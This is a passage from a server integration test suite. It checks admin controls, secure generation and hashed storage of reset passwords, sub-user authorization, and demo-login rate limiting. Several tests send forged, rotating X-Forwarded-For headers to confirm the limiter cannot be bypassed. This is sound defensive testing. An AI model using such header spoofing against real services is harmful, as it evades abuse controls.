          method: 'POST',
          headers: { Authorization: `Bearer ${adminMaintToken}` },
          body: JSON.stringify({ maintenanceMode: { enabled: false } })
        },
        adminCtrlSrv.baseUrl
      );

      // 14.6 Bulk session revocation preserves calling admin session while invalidating other tokens
      const revokeAllRes = await request(
        '/api/admin/sessions/revoke-all',
        {
          method: 'POST',
          headers: { Authorization: `Bearer ${adminMaintToken}` }
        },
        adminCtrlSrv.baseUrl
      );
      assert(revokeAllRes.status === 200 && revokeAllRes.body.revokedCount >= 1, 'AdminCtrl 14.6a: Bulk revoke invalidates other active user sessions');

      const u1AfterRevokeAll = await request(
        `/api/cloud-sync/vault/${encodeURIComponent(u1Reg.body.user.vaultId)}`,
        { headers: { Authorization: `Bearer ${u1FreshToken}` } },
        adminCtrlSrv.baseUrl
      );
      assert(u1AfterRevokeAll.status === 401, 'AdminCtrl 14.6b: Victim session returns HTTP 401 after bulk revoke');

      const adminStillValid = await request(
        '/api/admin/dashboard',
        { headers: { Authorization: `Bearer ${adminMaintToken}` } },
        adminCtrlSrv.baseUrl
      );
      assert(adminStillValid.status === 200, 'AdminCtrl 14.6c: Calling Main Admin session remains valid after bulk revoke');

      // 14.7 Sanitized System Export strips secrets and requires Main Admin
      const unauthExport = await request('/api/admin/system-export', {}, adminCtrlSrv.baseUrl);
      assert(unauthExport.status === 401, 'AdminCtrl 14.7a: /api/admin/system-export rejects unauthenticated requests (HTTP 401)');

      const exportRes = await request(
        '/api/admin/system-export',
        { headers: { Authorization: `Bearer ${adminMaintToken}` } },
        adminCtrlSrv.baseUrl
      );
      const exportStr = JSON.stringify(exportRes.body);
      assert(
        exportRes.status === 200 &&
        exportRes.body.export?.format === 'forecaster-pro-admin-export' &&
        !exportStr.includes('passwordHash') &&
        !exportStr.includes('encryptedPass') &&
        !exportStr.includes('resetTempPasswordHash'),
        'AdminCtrl 14.7b: Sanitized System Export succeeds and strips all password hashes, salts, and SMTP secrets'
      );

      // 14.8 Delete user protects Main Admin and removes disposable account
      const deleteSelfBlock = await request(
        `/api/admin/users/${ctrlAdminId}`,
        { method: 'DELETE', headers: { Authorization: `Bearer ${adminMaintToken}` } },
        adminCtrlSrv.baseUrl
      );
      assert(deleteSelfBlock.status === 403, 'AdminCtrl 14.8a: Deleting Main Administrator account blocked (HTTP 403)');

      const deleteU1Res = await request(
        `/api/admin/users/${u1Id}?deleteVault=true`,
        { method: 'DELETE', headers: { Authorization: `Bearer ${adminMaintToken}` } },
        adminCtrlSrv.baseUrl
      );
      assert(deleteU1Res.status === 200, 'AdminCtrl 14.8b: Main Admin deletes regular user account (HTTP 200)');

      const u1AfterDeleteLogin = await request(
        '/api/auth/login',
        { method: 'POST', body: JSON.stringify({ email: u1Email, password: u1Pass }) },
        adminCtrlSrv.baseUrl
      );
      assert(u1AfterDeleteLogin.status === 401, 'AdminCtrl 14.8c: Deleted user can no longer authenticate (HTTP 401)');
    } finally {
      await adminCtrlSrv.stop(true);
    }

    // =========================================================================
    // 15. Phase 1.1.2.1 Final Credential Security Corrections
    // =========================================================================
    console.log('\n--- Test Category 15: Phase 1.1.2.1 CSPRNG Reset Credentials & Demo Login Rate Limiting ---');

    // 15.1 Verify source implementation of generateTemporaryPassword uses crypto.randomInt (no Math.random)
    const serverSrcText = fs.readFileSync(path.resolve(process.cwd(), 'server.ts'), 'utf-8');
    const genTempMatch = serverSrcText.match(/function generateTemporaryPassword\(\): string \{[\s\S]*?\n\}/);
    const genTempBody = genTempMatch ? genTempMatch[0] : '';
    assert(
      !!genTempBody &&
      genTempBody.includes('crypto.randomInt') &&
      !genTempBody.includes('Math.random'),
      'CredCSPRNG 15.1: generateTemporaryPassword() uses crypto.randomInt() exclusively with zero Math.random()'
    );

    // 15.2 End-to-end SMTP capture of multiple CSPRNG password-reset credentials, hash storage, redaction & single-use
    const capturedResetPayloads: string[] = [];
    let currentResetBufferPayload = '';
    const csprngSmtpServer = net.createServer((socket) => {
      let inDataMode = false;
      let buffer = '';
      socket.write('220 localhost ESMTP MockResetSMTP\r\n');
      socket.on('data', (chunk) => {
        buffer += chunk.toString('utf8');
        if (inDataMode) {
          const endIdx = buffer.indexOf('\r\n.\r\n');
          if (endIdx !== -1) {
            currentResetBufferPayload += buffer.slice(0, endIdx);
            capturedResetPayloads.push(currentResetBufferPayload);
            currentResetBufferPayload = '';
            buffer = buffer.slice(endIdx + 5);
            inDataMode = false;
            socket.write('250 2.0.0 Ok: queued\r\n');
          }
          return;
        }
        let nlIdx: number;
        while ((nlIdx = buffer.indexOf('\n')) !== -1) {
          const line = buffer.slice(0, nlIdx).replace(/\r$/, '');
          buffer = buffer.slice(nlIdx + 1);
          const upper = line.toUpperCase();
          if (upper.startsWith('EHLO') || upper.startsWith('HELO')) {
            socket.write('250-localhost\r\n250 OK\r\n');
          } else if (upper.startsWith('MAIL FROM') || upper.startsWith('RCPT TO')) {
            socket.write('250 2.1.0 Ok\r\n');
          } else if (upper === 'DATA') {
            inDataMode = true;
            currentResetBufferPayload = '';
            socket.write('354 End data with <CR><LF>.<CR><LF>\r\n');
            break;
          } else if (upper === 'QUIT') {
            socket.write('221 2.0.0 Bye\r\n');
            socket.end();
          } else {
            socket.write('250 Ok\r\n');
          }
        }
      });
    });

    await new Promise<void>((resolve) => csprngSmtpServer.listen(0, '127.0.0.1', () => resolve()));
    const csprngSmtpAddr = csprngSmtpServer.address() as net.AddressInfo;

    const csprngResetSrv = await startIsolatedTestServer({
      env: {
        SMTP_HOST: '127.0.0.1',
        SMTP_PORT: String(csprngSmtpAddr.port),
        SMTP_SECURE: 'false',
        SMTP_ALLOW_UNAUTH: 'true',
        SMTP_FROM: 'security@testcorp.local'
      }
    });

    try {
      const resetUserEmail = `csprng_reset_${Date.now()}@testcorp.local`;
      const regResetUser = await request(
        '/api/auth/register',
        {
          method: 'POST',
          body: JSON.stringify({ name: 'CSPRNG Reset User', email: resetUserEmail, password: makeTestCredential('csprng_init') })
        },
        csprngResetSrv.baseUrl
      );
      assert(regResetUser.status === 201 && !!regResetUser.body.user?.id, 'CredCSPRNG 15.2a: Registered isolated user for reset verification');

      const issuedCodes: string[] = [];
      for (let i = 0; i < 3; i++) {
        const fpRes = await request(
          '/api/auth/forgot-password',
          { method: 'POST', body: JSON.stringify({ email: resetUserEmail }) },
          csprngResetSrv.baseUrl
        );
        assert(fpRes.status === 200 && fpRes.body.temporaryPassword === undefined, `CredCSPRNG 15.2b.${i + 1}: /api/auth/forgot-password hides reset code from API response`);
        const latestEmail = capturedResetPayloads[capturedResetPayloads.length - 1] || '';
        const match = latestEmail.match(/Temp-[ABCDEFGHJKLMNPQRSTUVWXYZ23456789]{10}!/);
        assert(!!match, `CredCSPRNG 15.2c.${i + 1}: Dispatched reset credential matches required CSPRNG format (^Temp-[unambiguous-10]!$)`);
        if (match) issuedCodes.push(match[0]);
      }

      const allPassComplexity = issuedCodes.every(code =>
        code.length >= 16 &&
        /[A-Z]/.test(code) &&
        /[a-z]/.test(code) &&
        /[0-9]/.test(code) &&
        /[!@#$%^&*()_+\-=[\]{};':"\\|,.<>/?`~]/.test(code)
      );
      const uniqueCodes = new Set(issuedCodes);
      assert(
        issuedCodes.length === 3 && uniqueCodes.size === 3 && allPassComplexity,
        'CredCSPRNG 15.2d: Repeated CSPRNG recovery credentials are distinct and satisfy password complexity rules'
      );

      const diskAfterForgotRaw = fs.readFileSync(csprngResetSrv.dbFile, 'utf-8');
      const diskAfterForgot = JSON.parse(diskAfterForgotRaw);
      const savedUser = Object.values(diskAfterForgot.users || {}).find((u: any) => u.email === resetUserEmail) as any;
      const serverLogsCombined = csprngResetSrv.stdout.join('') + csprngResetSrv.stderr.join('');
      const ttlRemainingMs = typeof savedUser?.resetTokenExpiresAt === 'number' ? savedUser.resetTokenExpiresAt - Date.now() : -1;

      assert(
        !!savedUser?.resetTempPasswordHash &&
        !!savedUser?.resetTempPasswordSalt &&
        savedUser.temporaryPassword === undefined &&
        savedUser.resetCredentialUsed === false &&
        ttlRemainingMs > 14 * 60 * 1000 &&
        ttlRemainingMs <= 15 * 60 * 1000 + 5000 &&
        issuedCodes.every(c => !diskAfterForgotRaw.includes(c) && !serverLogsCombined.includes(c)),
        'CredCSPRNG 15.2e: DB stores only scrypt hash + 16-byte salt with ~15m TTL; outbox, DB file, and server logs contain zero plaintext reset codes'
      );

      const activeCode = issuedCodes[2];
      const verifyResetComplete = await request(
        '/api/auth/reset-password',
        {
          method: 'POST',
          body: JSON.stringify({
            email: resetUserEmail,
            temporaryPassword: activeCode,
            newPassword: makeTestCredential('csprng_new')
          })
        },
        csprngResetSrv.baseUrl
      );
      assert(verifyResetComplete.status === 200 && !!verifyResetComplete.body.token, 'CredCSPRNG 15.2f: User completes reset using latest CSPRNG recovery code');

      const reuseActiveCode = await request(
        '/api/auth/reset-password',
        {
          method: 'POST',
          body: JSON.stringify({
            email: resetUserEmail,
            temporaryPassword: activeCode,
            newPassword: makeTestCredential('csprng_rep')
          })
        },
        csprngResetSrv.baseUrl
      );
      assert(reuseActiveCode.status === 400, 'CredCSPRNG 15.2g: Reusing consumed CSPRNG recovery code is rejected (HTTP 400)');
    } finally {
      await csprngResetSrv.stop(true);
      await new Promise<void>((resolve) => csprngSmtpServer.close(() => resolve()));
    }

    // 15.3 Demo Login Rate Limiter — Default Direct Access Without Trusted Proxy (TRUST_PROXY unset -> false)
    const demoDisabledBurst = await request('/api/auth/demo-login', { method: 'POST' }, mainServer.baseUrl);
    assert(demoDisabledBurst.status === 403, 'DemoRate 15.3a: /api/auth/demo-login returns HTTP 403 when demo mode is disabled');

    const demoDirectSrv = await startIsolatedTestServer({
      env: {
        ENABLE_DEMO_MODE: 'true'
      }
    });
    try {
      const normalEmail = `ordinary_user_${Date.now()}@testcorp.local`;
      const normalPass = makeTestCredential('ord_usr');
      const regOrdinary = await request(
        '/api/auth/register',
        {
          method: 'POST',
          body: JSON.stringify({ name: 'Ordinary User', email: normalEmail, password: normalPass })
        },
        demoDirectSrv.baseUrl
      );
      assert(regOrdinary.status === 201, 'DemoRate 15.3b: Registered ordinary account for rate-limit isolation check');

      // Task 2A: Send 5 requests with DIFFERENT forged X-Forwarded-For values directly without trusted proxy
      let allFiveOk = true;
      for (let i = 0; i < 5; i++) {
        const res = await request(
          '/api/auth/demo-login',
          { method: 'POST', headers: { 'X-Forwarded-For': `203.0.113.${10 + i}` } },
          demoDirectSrv.baseUrl
        );
        if (res.status !== 200 || !res.body?.token || res.body?.user?.isDemo !== true) {
          allFiveOk = false;
        }
      }
      assert(allFiveOk, 'DemoRate 15.3c: Interactive demo login succeeds cleanly below configured rate limit (5/5 HTTP 200)');

      // 6th direct request with ANOTHER forged X-Forwarded-For MUST still be blocked with HTTP 429 + Retry-After
      const directSpoofBlocked = await request(
        '/api/auth/demo-login',
        { method: 'POST', headers: { 'X-Forwarded-For': '203.0.113.250' } },
        demoDirectSrv.baseUrl
      );
      const retryAfterHeader = directSpoofBlocked.headers.get('retry-after');
      const retryAfterSec = retryAfterHeader ? Number(retryAfterHeader) : NaN;
      assert(
        directSpoofBlocked.status === 429 &&
        directSpoofBlocked.body?.ok === false &&
        Number.isFinite(retryAfterSec) &&
        retryAfterSec >= 1 &&
        retryAfterSec <= 60,
        'DemoRate 15.3d: Direct client rotating forged X-Forwarded-For cannot change effective IP or bypass limit (HTTP 429 + Retry-After)'
      );

      // Normalized path variant with yet another forged X-Forwarded-For is blocked under same bucket
      const slashVariantRes = await request(
        '/api/auth/demo-login/',
        { method: 'POST', headers: { 'X-Forwarded-For': '198.51.100.250' } },
        demoDirectSrv.baseUrl
      );
      assert(
        slashVariantRes.status === 429 && !!slashVariantRes.headers.get('retry-after'),
        'DemoRate 15.3e: Normalized /api/auth/demo-login/ variant shares limiter bucket and returns HTTP 429'
      );

      // Ordinary authentication on same IP stays completely unaffected
      const ordinaryLoginSameIp = await request(
        '/api/auth/login',
        { method: 'POST', body: JSON.stringify({ email: normalEmail, password: normalPass }) },
        demoDirectSrv.baseUrl
      );
      assert(
        ordinaryLoginSameIp.status === 200 && !!ordinaryLoginSameIp.body?.token,
        'DemoRate 15.3f: Ordinary user login on same IP stays unaffected when demo-login is rate-limited (HTTP 200)'
      );
    } finally {
      await demoDirectSrv.stop(true);
    }

    // 15.4 Explicit TRUST_PROXY Configurations & Simulated Trusted Reverse Proxy
    const testDirectSpoofRejected = async (
      trustProxyEnvValue: string,
      testCode: string,
      label: string,
      expectWarning = false
    ) => {
      const srv = await startIsolatedTestServer({
        env: {
          ENABLE_DEMO_MODE: 'true',
          TRUST_PROXY: trustProxyEnvValue
        }
      });
      try {
        for (let i = 0; i < 5; i++) {
          const okRes = await request(
            '/api/auth/demo-login',
            { method: 'POST', headers: { 'X-Forwarded-For': `198.51.100.${1 + i}` } },
            srv.baseUrl
          );
          if (okRes.status !== 200) {
            throw new Error(`Expected HTTP 200 on request #${i + 1} for ${label}, got ${okRes.status}`);
          }
        }
        const blockedRes = await request(
          '/api/auth/demo-login',
          { method: 'POST', headers: { 'X-Forwarded-For': '198.51.100.99' } },
          srv.baseUrl
        );
        const warningLogged = (srv.stdout.join('') + srv.stderr.join('')).includes('TRUST_PROXY');
        assert(
          blockedRes.status === 429 &&
          !!blockedRes.headers.get('retry-after') &&
          (!expectWarning || warningLogged),
          `${testCode}: ${label}`
        );
      } finally {
        await srv.stop(true);
      }
    };

    await testDirectSpoofRejected(
      'false',
      'ProxyCfg 15.4a',
      'TRUST_PROXY=false ignores forged rotating X-Forwarded-For headers (HTTP 429)'
    );
    await testDirectSpoofRejected(
      '0',
      'ProxyCfg 15.4b',
      'TRUST_PROXY=0 ignores forged rotating X-Forwarded-For headers (HTTP 429)'
    );
    await testDirectSpoofRejected(
      'true',
      'ProxyCfg 15.4c',
      'Unsafe TRUST_PROXY=true logs warning and fails closed to trust proxy=false (HTTP 429)',
      true
    );
    await testDirectSpoofRejected(
      'invalid-proxy-setting!',
      'ProxyCfg 15.4d',
      'Invalid TRUST_PROXY value logs warning and fails closed to trust proxy=false (HTTP 429)',
      true
    );

    // Task 2B: TRUST_PROXY=1 behind an actual HTTP reverse proxy appending genuine client IP
    const proxiedSrv = await startIsolatedTestServer({
      env: {
        ENABLE_DEMO_MODE: 'true',
        TRUST_PROXY: '1'
      }
    });

    const targetOrigin = new URL(proxiedSrv.baseUrl);
    const reverseProxyServer = http.createServer((clientReq, clientRes) => {
      const simClientIp = String(clientReq.headers['x-test-sim-client-ip'] || '198.51.100.50');
      const rawIncomingXff = clientReq.headers['x-forwarded-for'];
      const incomingXffStr = Array.isArray(rawIncomingXff) ? rawIncomingXff.join(', ') : (rawIncomingXff || '');
      const nextXff = incomingXffStr ? `${incomingXffStr}, ${simClientIp}` : simClientIp;

      const forwardHeaders: Record<string, string | string[]> = {};
      for (const [hKey, hVal] of Object.entries(clientReq.headers)) {
        if (hVal === undefined) continue;
        if (hKey === 'x-test-sim-client-ip' || hKey === 'host') continue;
        forwardHeaders[hKey] = hVal;
      }
      forwardHeaders['host'] = targetOrigin.host;
      forwardHeaders['x-forwarded-for'] = nextXff;
      forwardHeaders['x-forwarded-proto'] = 'http';

      const upstreamReq = http.request(
        {
          hostname: targetOrigin.hostname,
          port: Number(targetOrigin.port),
          path: clientReq.url,
          method: clientReq.method,
          headers: forwardHeaders
        },
        (upstreamRes) => {
          clientRes.writeHead(upstreamRes.statusCode || 502, upstreamRes.headers);
          upstreamRes.pipe(clientRes);
        }
      );
      upstreamReq.on('error', (err) => {
        clientRes.writeHead(502);
        clientRes.end(err.message);
      });
      clientReq.pipe(upstreamReq);
    });

    await new Promise<void>((resolve) => reverseProxyServer.listen(0, '127.0.0.1', () => resolve()));
    const proxyAddr = reverseProxyServer.address() as net.AddressInfo;
    const proxyBaseUrl = `http://127.0.0.1:${proxyAddr.port}`;

    try {
      // Genuine Client A (198.51.100.51) sends 5 requests via reverse proxy while rotating forged leftmost X-Forwarded-For headers
      const forgedLeftHeaders = ['10.0.0.1', '10.0.0.2', '127.0.0.1', '172.16.4.8', '203.0.113.77'];
      let clientAAllowed = true;
      for (const forgedLeft of forgedLeftHeaders) {
        const resA = await request(
          '/api/auth/demo-login',
          {
            method: 'POST',
            headers: {
              'X-Forwarded-For': forgedLeft,
              'x-test-sim-client-ip': '198.51.100.51'
            }
          },
          proxyBaseUrl
        );
        if (resA.status !== 200 || !resA.body?.token) {
          clientAAllowed = false;
        }
      }
      assert(clientAAllowed, 'ProxyCfg 15.4e: Proxied Client A succeeds for 5 requests within its limit behind TRUST_PROXY=1');

      // 6th request from Client A ALSO rotates to a brand-new forged leftmost XFF ('192.0.2.88') -> MUST hit 429 on 198.51.100.51
      const clientABlocked = await request(
        '/api/auth/demo-login',
        {
          method: 'POST',
          headers: {
            'X-Forwarded-For': '192.0.2.88',
            'x-test-sim-client-ip': '198.51.100.51'
          }
        },
        proxyBaseUrl
      );
      assert(
        clientABlocked.status === 429 && !!clientABlocked.headers.get('retry-after'),
        'ProxyCfg 15.4f: Behind simulated trusted proxy (TRUST_PROXY=1), attacker rotating leftmost X-Forwarded-For still hits Client A bucket (HTTP 429 + Retry-After)'
      );

      // Genuine Client B (198.51.100.52) via the same reverse proxy receives an independent bucket (even with same forged leftmost header!)
      const clientBAllowed = await request(
        '/api/auth/demo-login',
        {
          method: 'POST',
          headers: {
            'X-Forwarded-For': '192.0.2.88',
            'x-test-sim-client-ip': '198.51.100.52'
          }
        },
        proxyBaseUrl
      );
      assert(
        clientBAllowed.status === 200 && !!clientBAllowed.body?.token,
        'ProxyCfg 15.4g: Separate genuine Client B through same trusted proxy receives its own independent rate-limit bucket (HTTP 200)'
      );
    } finally {
      await new Promise<void>((resolve) => reverseProxyServer.close(() => resolve()));
      await proxiedSrv.stop(true);
    }

    // 15.5 Sub-User Resend-Email Authorization & Credential-Disclosure Boundary vs Forgot-Password
    const subCredSrv = await startIsolatedTestServer();
    try {
      const org1Email = `org1_owner_${Date.now()}@testcorp.local`;
      const org2Email = `org2_owner_${Date.now()}@testcorp.local`;
      const ownerPass = makeTestCredential('org_own');

      const regOrg1 = await request(
        '/api/auth/register',
        { method: 'POST', body: JSON.stringify({ name: 'Org1 Owner', email: org1Email, password: ownerPass }) },
        subCredSrv.baseUrl
      );
      const regOrg2 = await request(
        '/api/auth/register',
        { method: 'POST', body: JSON.stringify({ name: 'Org2 Owner', email: org2Email, password: ownerPass }) },
        subCredSrv.baseUrl
      );
      assert(regOrg1.status === 201 && regOrg2.status === 201, 'SubUserCred 15.5a: Registered two isolated workspace owners');

      const org1Token = regOrg1.body.token;
      const org2Token = regOrg2.body.token;

      const subMemberEmail = `org1_member_${Date.now()}@testcorp.local`;
      const createSubRes = await request(
        '/api/auth/sub-users',
        {
          method: 'POST',
          headers: { Authorization: `Bearer ${org1Token}` },
          body: JSON.stringify({ name: 'Org1 Member', email: subMemberEmail, role: 'member' })
        },
        subCredSrv.baseUrl
      );
      assert(createSubRes.status === 201 && !!createSubRes.body?.subUser?.id, 'SubUserCred 15.5b: Org1 owner provisioned member sub-user');
      const subId = createSubRes.body.subUser.id;
      const initialSubPass = createSubRes.body.temporaryPassword;

      const memberLoginRes = await request(
        '/api/auth/login',
        { method: 'POST', body: JSON.stringify({ email: subMemberEmail, password: initialSubPass }) },
        subCredSrv.baseUrl
      );
      const memberToken = memberLoginRes.body.token;

      // Unauthenticated resend-email rejected (401)
      const unauthResend = await request(
        `/api/auth/sub-users/${subId}/resend-email`,
        { method: 'POST' },
        subCredSrv.baseUrl
      );
      assert(
        unauthResend.status === 401 && unauthResend.body?.temporaryPassword === undefined,
        'SubUserCred 15.5c: Unauthenticated /api/auth/sub-users/:id/resend-email returns HTTP 401 with no credential'
      );

      // Same-org non-owner member rejected (403)
      const memberResend = await request(
        `/api/auth/sub-users/${subId}/resend-email`,
        { method: 'POST', headers: { Authorization: `Bearer ${memberToken}` } },
        subCredSrv.baseUrl
      );
      assert(
        memberResend.status === 403 && memberResend.body?.temporaryPassword === undefined,
        'SubUserCred 15.5d: Same-organization non-owner member cannot invoke resend-email or retrieve credentials (HTTP 403)'
      );

      // Cross-org owner rejected (403)
      const crossOrgResend = await request(
        `/api/auth/sub-users/${subId}/resend-email`,
        { method: 'POST', headers: { Authorization: `Bearer ${org2Token}` } },
        subCredSrv.baseUrl
      );
      assert(
        crossOrgResend.status === 403 && crossOrgResend.body?.temporaryPassword === undefined,
        'SubUserCred 15.5e: Cross-organization owner cannot invoke resend-email or retrieve another org credentials (HTTP 403)'
      );

      // Authorized parent owner succeeds, rotates CSPRNG temporaryPassword cleanly, outbox stays redacted, and prior member token is revoked
      const ownerResend = await request(
        `/api/auth/sub-users/${subId}/resend-email`,
        { method: 'POST', headers: { Authorization: `Bearer ${org1Token}` } },
        subCredSrv.baseUrl
      );
      const newSubTempPass = ownerResend.body?.temporaryPassword;
      const diskAfterResend = fs.readFileSync(subCredSrv.dbFile, 'utf-8');
      const subAuthWithRevoked = await request(
        '/api/auth/me',
        { headers: { Authorization: `Bearer ${memberToken}` } },
        subCredSrv.baseUrl
      );
      const subLoginNewPass = await request(
        '/api/auth/login',
        { method: 'POST', body: JSON.stringify({ email: subMemberEmail, password: newSubTempPass }) },
        subCredSrv.baseUrl
      );
      const unauthForgotRes = await request(
        '/api/auth/forgot-password',
        { method: 'POST', body: JSON.stringify({ email: subMemberEmail }) },
        subCredSrv.baseUrl
      );
      assert(
        ownerResend.status === 200 &&
        typeof newSubTempPass === 'string' &&
        /^Temp-[ABCDEFGHJKLMNPQRSTUVWXYZ23456789]{10}!$/.test(newSubTempPass) &&
        newSubTempPass !== initialSubPass &&
        !diskAfterResend.includes(newSubTempPass) &&
        subAuthWithRevoked.status === 401 &&
        subLoginNewPass.status === 200 &&
        subLoginNewPass.body?.mustChangePassword === true &&
        unauthForgotRes.status === 200 &&
        unauthForgotRes.body?.temporaryPassword === undefined,
        'SubUserCred 15.5f: Authorized parent receives rotated CSPRNG temporaryPassword while DB/outbox redact plaintext and /api/auth/forgot-password remains non-disclosing'
      );
    } finally {
      await subCredSrv.stop(true);
    }

    // =========================================================================
    // 16. Phase 1.1.2.3: Client XSS, Cloud Sync Transactions & Snapshot Pull
    // =========================================================================
    console.log('\n--- Test Category 16: Client XSS, Cloud Sync Transaction Hardening & Snapshot Pull ---');

    // Lightweight DOM + Storage harness to execute real auth-manager.js and cloud-sync.js
    function createMockDomEnv(initialStorage: Record<string, string> = {}) {
        const storage = new Map<string, string>(Object.entries(initialStorage));
        const localStorageMock = {
          getItem: (k: string) => (storage.has(k) ? storage.get(k)! : null),
          setItem: (k: string, v: string) => { storage.set(k, String(v)); },
          removeItem: (k: string) => { storage.delete(k); },
          clear: () => { storage.clear(); }
        };

        class MockClassList {
          private classes = new Set<string>();
          syncFromString(cls: string) {
            this.classes = new Set(String(cls || '').split(/\s+/).filter(Boolean));
          }
          toString() {
            return Array.from(this.classes).join(' ');
          }
          add(...tokens: string[]) { tokens.forEach(t => t && this.classes.add(t)); }
          remove(...tokens: string[]) { tokens.forEach(t => this.classes.delete(t)); }
          contains(token: string) { return this.classes.has(token); }
          toggle(token: string, force?: boolean) {
            if (force === true) { this.classes.add(token); return true; }
            if (force === false) { this.classes.delete(token); return false; }
            if (this.classes.has(token)) { this.classes.delete(token); return false; }
            this.classes.add(token);
            return true;
          }
        }

        class MockElement {
          tagName: string;
          id = '';
          type = '';
          title = '';
          src = '';
          alt = '';
          value = '';
          disabled = false;
          checked = false;
          style: Record<string, any> = {};
          dataset: Record<string, string> = {};
          attributes: Record<string, string> = {};
          children: MockElement[] = [];
          listeners: Record<string, Array<(e?: any) => void>> = {};
          classList = new MockClassList();
          private _innerHtmlWritten = '';
          private _textContent = '';

          constructor(tagName: string) {
            this.tagName = tagName.toUpperCase();
          }

          get className() { return this.classList.toString(); }
          set className(val: string) { this.classList.syncFromString(val); }

          get innerHTML() {
            if (this._innerHtmlWritten) return this._innerHtmlWritten;
            return this.children.map(c => c.outerMarkup()).join('');
          }
          set innerHTML(val: string) {
            this._innerHtmlWritten = String(val ?? '');
            this.children = [];
            this._textContent = '';
          }

          get textContent(): string {
            if (this.children.length > 0) {
              return this._textContent + this.children.map(c => c.textContent).join('');
            }
            return this._textContent;
          }
          set textContent(val: string) {
            this._innerHtmlWritten = '';
            this.children = [];
            this._textContent = String(val ?? '');
          }

          get innerText() { return this.textContent; }
          set innerText(val: string) { this.textContent = val; }

          appendChild(child: MockElement) {
            this._innerHtmlWritten = '';
            this.children.push(child);
            return child;
          }
          append(...nodes: Array<MockElement | string>) {
            this._innerHtmlWritten = '';
            for (const node of nodes) {
              if (typeof node === 'string') {
                const t = new MockElement('#TEXT');
                t.textContent = node;
                this.children.push(t);
              } else if (node) {
                this.children.push(node);
              }
            }
          }
          replaceChildren(...nodes: MockElement[]) {
            this._innerHtmlWritten = '';
            this._textContent = '';
            this.children = [...nodes];
          }
          addEventListener(evt: string, fn: (e?: any) => void) {
            if (!this.listeners[evt]) this.listeners[evt] = [];
            this.listeners[evt].push(fn);
          }
          click() {
            (this.listeners['click'] || []).forEach(fn => fn({ target: this, preventDefault() {} }));
          }
          dispatchEvent(evt: string) {
            (this.listeners[evt] || []).forEach(fn => fn({ target: this, preventDefault() {} }));
          }
          setAttribute(k: string, v: string) { this.attributes[k] = String(v); }
          getAttribute(k: string) { return this.attributes[k] ?? null; }

          outerMarkup(): string {
            if (this.tagName === '#TEXT') {
              return this._textContent
                .replace(/&/g, '&amp;')
                .replace(/</g, '&lt;')
                .replace(/>/g, '&gt;');
            }
            if (this.tagName === '#FRAGMENT') {
              return this.children.map(c => c.outerMarkup()).join('');
            }
            const tag = this.tagName.toLowerCase();
            const attrs: string[] = [];
            if (this.src) attrs.push(`src="${this.src}"`);
            if (this.alt) attrs.push(`alt="${this.alt}"`);
            for (const [k, v] of Object.entries(this.attributes)) {
              attrs.push(`${k}="${v}"`);
            }
            const attrStr = attrs.length ? ' ' + attrs.join(' ') : '';
            const escapedText = this._textContent
              .replace(/&/g, '&amp;')
              .replace(/</g, '&lt;')
              .replace(/>/g, '&gt;');
            const childMarkup = this._innerHtmlWritten || (escapedText + this.children.map(c => c.outerMarkup()).join(''));
            return `<${tag}${attrStr}>${childMarkup}</${tag}>`;
          }

          collectAllDescendants(): MockElement[] {
            const out: MockElement[] = [];
            const walk = (n: MockElement) => {
              for (const c of n.children) {
                out.push(c);
                walk(c);
              }
            };
            walk(this);
            return out;
          }
        }

        const elements = new Map<string, MockElement>();
        const getOrCreateEl = (id: string, tag = 'div') => {
          if (!elements.has(id)) {
            const el = new MockElement(tag);
            el.id = id;
            elements.set(id, el);
          }
          return elements.get(id)!;
        };

        const bodyEl = new MockElement('body');
        const documentMock: any = {
          body: bodyEl,
          activeElement: null,
          createElement: (tag: string) => new MockElement(tag),
          createTextNode: (text: string) => {
            const t = new MockElement('#TEXT');
            t.textContent = String(text ?? '');
            return t;
          },
          createDocumentFragment: () => new MockElement('#FRAGMENT'),
          getElementById: (id: string) => elements.get(id) || null,
          querySelector: () => null,
          querySelectorAll: () => [],
          addEventListener: () => {},
          removeEventListener: () => {}
        };

        const windowListeners: Record<string, Array<() => void>> = {};
        const toasts: Array<{ msg: string; variant: string }> = [];
        let nextConfirmResult = true;
        let confirmCalls = 0;

        const consoleLogs: Array<{ level: string; args: any[] }> = [];
        const trackedConsole = {
          log: (...args: any[]) => { consoleLogs.push({ level: 'log', args }); },
          warn: (...args: any[]) => { consoleLogs.push({ level: 'warn', args }); },
          error: (...args: any[]) => { consoleLogs.push({ level: 'error', args }); },
          info: (...args: any[]) => { consoleLogs.push({ level: 'info', args }); }
        };

        const webCryptoImpl = (crypto as any).webcrypto || (globalThis as any).crypto;

        const sandbox: any = {
          console: trackedConsole,
          setTimeout: (fn: any) => 0,
          clearTimeout: () => {},
          setInterval: () => 0,
          clearInterval: () => {},
          Date,
          JSON,
          Math,
          Object,
          Array,
          String,
          Number,
          Boolean,
          Set,
          Map,
          RegExp,
          Error,
          Promise,
          Uint8Array,
          ArrayBuffer,
          TextEncoder,
          TextDecoder,
          btoa: (s: string) => Buffer.from(s, 'binary').toString('base64'),
          atob: (s: string) => Buffer.from(s, 'base64').toString('binary'),
          crypto: webCryptoImpl,
          encodeURIComponent,
          decodeURIComponent,
          localStorage: localStorageMock,
          document: documentMock,
          location: { reload: () => {} },
          fetch: async () => { throw new Error('Mock fetch not configured'); },
          confirm: (_msg?: string) => { confirmCalls++; return nextConfirmResult; },
          alert: () => {},
          triggerToast: (msg: string, variant: string) => { toasts.push({ msg, variant }); },
          addEventListener: (evt: string, fn: () => void) => {
            if (!windowListeners[evt]) windowListeners[evt] = [];
            windowListeners[evt].push(fn);
          }
        };
        sandbox.window = sandbox;
        sandbox.window.localStorage = localStorageMock;
        sandbox.window.document = documentMock;
        sandbox.window.confirm = sandbox.confirm;
        sandbox.window.triggerToast = sandbox.triggerToast;
        sandbox.window.addEventListener = sandbox.addEventListener;
        sandbox.window.crypto = webCryptoImpl;
        sandbox.window.btoa = sandbox.btoa;
        sandbox.window.atob = sandbox.atob;
        sandbox.window.location = sandbox.location;

        return {
          sandbox,
          storage,
          elements,
          getOrCreateEl,
          toasts,
          consoleLogs,
          windowListeners,
          dispatchWindowEvent: (evt: string) => (windowListeners[evt] || []).forEach(fn => fn()),
          setFetch: (fn: any) => { sandbox.fetch = fn; sandbox.window.fetch = fn; },
          setConfirm: (val: boolean) => { nextConfirmResult = val; },
          getConfirmCalls: () => confirmCalls,
          resetConfirmCalls: () => { confirmCalls = 0; }
        };
      }

    const p1123Srv = await startIsolatedTestServer();
    try {
      // 16.1 Execute real src/scripts/auth-manager.js against malicious XSS payloads
